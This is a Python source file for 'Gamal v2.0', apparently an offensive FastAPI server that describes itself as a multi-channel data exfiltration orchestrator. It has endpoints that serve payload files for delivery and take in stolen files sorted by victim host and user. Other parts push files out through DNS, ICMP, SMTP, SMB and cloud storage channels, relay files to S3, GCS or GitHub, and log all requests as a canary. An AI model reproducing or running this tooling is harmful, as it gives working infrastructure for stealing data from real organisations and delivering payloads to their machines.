#!/usr/bin/env python3
"""Gamal v2.0 - FastAPI-based multi-channel data exfiltration orchestrator.

Replaces the original gamal.py with:
- FastAPI (async-native concurrency via uvicorn)
- Pluggable channel modules for DNS/ICMP/SMTP/SMB/Cloud/Timing
"""

import argparse
import asyncio
import json
import os
import tempfile
import uuid
from contextlib import asynccontextmanager
from datetime import datetime as date

from fastapi import Depends, FastAPI, Request
from fastapi.responses import FileResponse, JSONResponse, HTMLResponse
from werkzeug.utils import secure_filename
import yaml

# --------------- globals (CLI / routes / lifespan) ---------------

_args = None  # argparse namespace - set by main() for route access
_config = {}  # loaded from config.yaml in lifespan startup
_global_args = None  # same as _args, exposed to lifespan for crypto_key

_relay_config = {}   # cloud_relay config loaded at startup
_relay_secret = ""   # generated or read from config
_relay_url = ""      # full printable URL


# --------------- app setup ---------------

@asynccontextmanager
async def lifespan(app: FastAPI):
    """Load channels on startup, stop them on shutdown."""
    global _config
    cfg_path = getattr(_global_args, "config", "config.yaml") if _global_args else "config.yaml"
    _config.update(load_config(cfg_path))
    crypto_key = getattr(_global_args, "crypto_key", "") if _global_args else ""
    if crypto_key:
        _config.setdefault("crypto_key", crypto_key)
    from channels import start_all as _start_channels
    _start_channels(_config)

    # Cloud relay setup
    cloud_cfg = (_config or {}).get("cloud_relay", {}) or {}
    if cloud_cfg.get("enabled") and cloud_cfg.get("backend"):
        global _relay_config, _relay_secret, _relay_url
        _relay_secret = (cloud_cfg.get("url_secret") or "").strip()
        if not _relay_secret:
            import secrets as _secrets
            _relay_secret = _secrets.token_urlsafe(32)
        _relay_config = cloud_cfg
    yield
    from channels import stop_all as _stop_channels
    _stop_channels()


app = FastAPI(title="Gamal", version="2.0.0", lifespan=lifespan)

UploadPath = "received"
os.makedirs(UploadPath, exist_ok=True)
# /f/ served by explicit route below - FastAPI routing order makes this unreliable


# --------------- config loading ---------------

def load_config(path="config.yaml"):
    if not os.path.exists(path):
        return {}
    with open(path) as f:
        return yaml.safe_load(f) or {}


# --------------- log helper ---------------

def _write_log(log_file, url, requester, method, path="", headers=None, get_args=None, post_args=None, json_data=None):
    """Write structured log entry to file (preserves original gamal.py logging)."""
    with open(log_file, "a") as lf:
        lf.write("-" * 33 + "\n")
        lf.write(f"Time: {date.now()} \n")
        lf.write(f"URL: {url} \n")
        lf.write(f"Requester: {requester} \n")
        lf.write(f"Method: {method} \n")
        if path:
            lf.write(f"Path: {path} \n")
        if headers:
            hdr_str = str(headers).replace("\r\n", " | ").replace(" |  |", "")
            lf.write(f"Headers: {hdr_str}\n")
        if get_args:
            lf.write(f"Get Args: {json.dumps(get_args)} \n")
        if post_args:
            try:
                lf.write(f"Post Args: {json.dumps(post_args)} \n")
            except Exception:
                pass
        if json_data is not None:
            lf.write(f"JSON Data: {json.dumps(json_data)}\n")
        lf.write("\n")


# --------------- routes (preserved from original gamal.py) ---------------

@app.get("/info", tags=["info"])
@app.post("/info", tags=["info"])
def info():
    """Version info endpoint - unchanged from original."""
    return JSONResponse(content={"version": "Gamal v2.0", "author": "Milad Fadavvi"})


@app.get("/f/{path:path}", tags=["payloads"])
@app.post("/f/{path:path}", tags=["payloads"])
def send_payload(path: str, request: Request):
    """Serve payload files from ./f/ directory - unchanged from original."""
    log_file = getattr(_args, "log", "gamal.log")
    _write_log(
        log_file,
        url=str(request.url),
        requester=request.client.host if request.client else "unknown",
        method=request.method,
        path=request.url.path,
        headers=dict(request.headers) if hasattr(request, "headers") else None,
        get_args=dict(request.query_params),
    )
    full_path = os.path.join("f", secure_filename(path))
    if not os.path.abspath(full_path).startswith(os.path.abspath("f") + os.sep):
        return JSONResponse(content={"error": "Path traversal blocked"}, status_code=403)
    if os.path.isfile(full_path):
        return FileResponse(full_path)
    return JSONResponse(content={"error": "Not found"}, status_code=404)


@app.post("/e/upload", tags=["exfiltration"])
async def upload_file(request: Request):
    """Core exfiltration endpoint - adapted from original gamal.py to FastAPI."""
    form = await request.form()
    file_field = form.get("file")

    if not file_field or str(file_field) == "":
        return JSONResponse(content={"error": "No file selected"}, status_code=400)

    # Read file content (async-safe)
    content = file_field.file.read() if hasattr(file_field, "file") else file_field

    # Enforce max upload size from config
    max_size = (_config or {}).get("max_upload_size", 50 * 1024 * 1024)
    if max_size > 0 and len(content) > max_size:
        return JSONResponse(
            content={"error": f"File too large (max {max_size / (1024*1024):.0f}MB)"},
            status_code=413,
        )

    filepath = os.path.join(UploadPath, request.client.host + "-" + str(uuid.uuid1()) + "-" + secure_filename(file_field.filename))

    log_file = getattr(_args, "log", "gamal.log")
    _write_log(
        log_file,
        url=str(request.url),
        requester=request.client.host if request.client else "unknown",
        method=request.method,
        path="/e/upload/",
        headers=dict(request.headers) if hasattr(request, "headers") else None,
        get_args=dict(request.query_params),
        post_args=form._data if hasattr(form, "_data") else dict(form),
    )

    # Optional host/user directory organization (same logic as original)
    host_param = request.query_params.get("host", "")
    user_param = request.query_params.get("user", "")
    if host_param or user_param:
        HostName = secure_filename(host_param)
        User = secure_filename(user_param)
        FileName = secure_filename(file_field.filename)
        UniqueName = f"{User}--{request.client.host}-{FileName}"
        os.makedirs(name=os.path.join(UploadPath, HostName), exist_ok=True)
        filepath = os.path.join(UploadPath, HostName, UniqueName)

    # Path traversal protection (same as original)
    if not os.path.abspath(filepath).startswith(os.path.abspath(UploadPath) + os.sep):
        return JSONResponse(content={"error": "Go Hack Yourself!"}, status_code=400)

    with open(filepath, "wb") as f:
        f.write(content)

    return JSONResponse(content={"message": "File uploaded successfully!"}, status_code=200)


# --- Channel exfiltration endpoints ---

@app.post("/e/exfil", tags=["exfiltration"])
async def exfil_endpoint(request: Request):
    """Trigger exfiltration of a specific file through all channel senders."""
    form = await request.form()
    filepath = form.get("filepath", "")

    if not filepath or not os.path.isfile(filepath):
        return JSONResponse(content={"error": "File path required and must exist"}, status_code=400)

    from channels import exfil as _exfil_ch
    result = _exfil_ch(filepath, channels=None)  # all senders
    return JSONResponse(content=result)


@app.post("/e/relay/{secret}", tags=["cloud_relay"])
async def relay_endpoint(request: Request, secret: str):
    """Upload file directly to configured cloud storage -- same pattern as /e/upload."""
    if not _relay_config or not _relay_secret:
        return JSONResponse(content={"error": "Cloud relay not configured"}, status_code=503)
    if secret != _relay_secret:
        return JSONResponse(content={"error": "Forbidden"}, status_code=403)

    form = await request.form()
    file_field = form.get("file")
    if not file_field:
        return JSONResponse(content={"error": "No file selected"}, status_code=400)

    content = file_field.file.read() if hasattr(file_field, "file") else file_field
    if not content:
        return JSONResponse(content={"error": "File is empty"}, status_code=400)
    max_size = (_config or {}).get("max_upload_size", 50 * 1024 * 1024)
    if max_size > 0 and len(content) > max_size:
        return JSONResponse(content={"error": f"File too large (max {max_size / (1024*1024):.0f}MB)"}, status_code=413)

    def _do_upload(data):
        fd, tmp_path = tempfile.mkstemp()
        os.write(fd, data)
        os.close(fd)
        backend = _relay_config["backend"]
        creds = (_relay_config.get("creds") or {}).get(backend, {})

        if backend == "s3":
            from channels.cloud import upload_to_s3
            result = upload_to_s3(tmp_path, creds.get("bucket_name"), creds.get("aws_key"), creds.get("aws_secret"), creds.get("credentials_file"))
        elif backend == "gcs":
            from channels.cloud import upload_to_gcs
            result = upload_to_gcs(tmp_path, creds.get("bucket_name"), creds.get("credentials_path"))
        elif backend == "github":
            from channels.cloud import upload_to_github
            result = upload_to_github(tmp_path, creds.get("repo_token"), creds.get("repo_name"))
        else:
            os.unlink(tmp_path)
            return {"status": "error", "error": f"Unknown backend: {backend}"}

        try:
            os.unlink(tmp_path)
        except OSError:
            pass
        result["name"] = secure_filename(file_field.filename)
        return result

    result = await asyncio.to_thread(_do_upload, content)
    status = "uploaded" if result.get("status") == "uploaded" else "error"
    return JSONResponse(content={
        "status": status,
        "message": "Cloud relay received your file." if status == "uploaded" else f"Failed: {result.get('error', 'Unknown error')}",
    })


# Catch-all canary - handles ALL unmatched paths including "/"
@app.api_route("/{path:path}", methods=["GET", "POST"], tags=["canary"])
async def canary(path: str = "", request: Request = None):
    """Universal logger / canary for all other unmatched paths."""
    log_file = getattr(_args, "log", "gamal.log")
    try:
        post_data = await request.form()
    except Exception:
        post_data = None
    try:
        json_body = await request.json() if hasattr(request, "json") else None
    except Exception:
        json_body = None

    _write_log(
        log_file,
        url=str(request.url),
        requester=request.client.host if request.client else "unknown",
        method=request.method,
        path=path,
        headers=dict(request.headers) if hasattr(request, "headers") else None,
        get_args=dict(request.query_params),
        post_args=dict(post_data) if post_data else None,
        json_data=json_body,
    )

    canary = getattr(_args, "canary", "booqbooqGamal")
    return HTMLResponse(content=f"<html><b>{canary}</b></html>", status_code=200)


# --------------- CLI ---------------

def _print_delivery_urls(hostname):
    """Print available payload URLs from ./f/ (replaces PrirntFileURLs)."""
    if not os.path.exists("f"):
        print("The path [./f/] does not exist.")
        return
    print("-=" * 13)
    for root, _, files in os.walk("f"):
        for file in files:
            rel_path = os.path.relpath(os.path.join(root, file), start="f")
            url = f"https://{hostname}/f/{rel_path.replace(os.sep, '/')}"
            print(url)
    print("-=" * 13)


def main():
    global _args

    parser = argparse.ArgumentParser(
        description=(
            "Gamal v2.0:\n"
            "Multi-channel data exfiltration orchestrator.\n\n"
            "Usage: uvicorn main:app --port 1337 --host 0.0.0.0\n"
            "Or:   python -m gamal start --channels dns,smb --port 1337\n"
        ),
    )

    # Common server options - always available regardless of subcommand
    parser.add_argument("--log", default="gamal.log", help="Path to log file")
    parser.add_argument("--port", default=1337, type=int, help="Listening port")
    parser.add_argument("--ip", default="0.0.0.0", help="Bind address (e.g. 0.0.0.0 or 127.0.0.1)")
    parser.add_argument("--canary", default="booqbooqGamal", help="Canary token string")
    parser.add_argument("--cert", help="Fullchain PEM file for HTTPS")
    parser.add_argument("--key", help="SSL private key file")
    parser.add_argument("--host", help="External hostname or IP (format: FQDN:PORT)")
    parser.add_argument("--delivery", action="store_true", help="Show payload URLs from ./f/")
    parser.add_argument("--crypto-key", default="", help="Encryption key for channels that support it (e.g. SMTP). Empty = no encryption.")
    parser.add_argument("--config", default="config.yaml", help="Path to config file")

    sub = parser.add_subparsers(dest="command")

    # 'start' subcommand (default behavior - same as original)
    start_p = sub.add_parser("start", help="Start the Gamal server")
    start_p.set_defaults(command="start")  # default when no subcommand given
    start_p.add_argument("--channels", default="", help="Comma-separated channels to enable")

    # 'deliver' subcommand
    deliver_p = sub.add_parser("deliver", help="Show payload delivery URLs")
    deliver_p.add_argument("--host", required=True, help="External hostname (e.g. example.com:443)")

    args = parser.parse_args()
    _args = args  # global for routes to access
    _global_args = args  # also expose for lifespan startup

    if args.command == "deliver":
        _print_delivery_urls(args.host)
        return

    # Default: start server - always over HTTPS
    delivery = getattr(args, "delivery", False)
    if delivery:
        _print_delivery_urls(getattr(args, "host") or args.ip)

    ssl_args = {}  # passed to uvicorn.run() as **ssl_args

    if args.cert and args.key:
        # User-provided certificate - pass paths directly to uvicorn
        ssl_args["ssl_keyfile"] = args.key
        ssl_args["ssl_certfile"] = args.cert
    else:
        # Auto-generate a self-signed adhoc cert on-the-fly
        from cryptography import x509
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa

        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        subject = issuer = x509.Name([
            x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Gamal"),
            x509.NameAttribute(NameOID.COMMON_NAME, "localhost"),
        ])
        cert = (
            x509.CertificateBuilder()
            .subject_name(subject)
            .issuer_name(issuer)
            .public_key(key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(date.now() - __import__("datetime").timedelta(days=1))
            .not_valid_after(date.now() + __import__("datetime").timedelta(days=365))
            .sign(key, hashes.SHA256())
        )

        import tempfile
        _cert_fd, ssl_args["ssl_certfile"] = tempfile.mkstemp(suffix=".pem")
        _key_fd, ssl_args["ssl_keyfile"] = tempfile.mkstemp(suffix=".pem")
        os.write(_cert_fd, cert.public_bytes(serialization.Encoding.PEM))
        os.close(_cert_fd)
        os.write(_key_fd, key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.TraditionalOpenSSL,
            serialization.NoEncryption(),
        ))
        os.close(_key_fd)

    import uvicorn
    print(f"[gamal] Starting on https://{args.ip}:{args.port}")
    if args.cert and args.key:
        print(f"[gamal] HTTPS using user-provided cert ({args.cert})")
    else:
        print("[gamal] HTTPS with auto-generated self-signed certificate")
    if _relay_secret:
        global _relay_url
        _relay_url = f"https://{args.ip}:{args.port}/e/relay/{_relay_secret}"
        print(f"[gamal] Cloud relay: {_relay_url}")
    uvicorn.run(app, host=args.ip, port=args.port, **ssl_args)


if __name__ == "__main__":
    main()
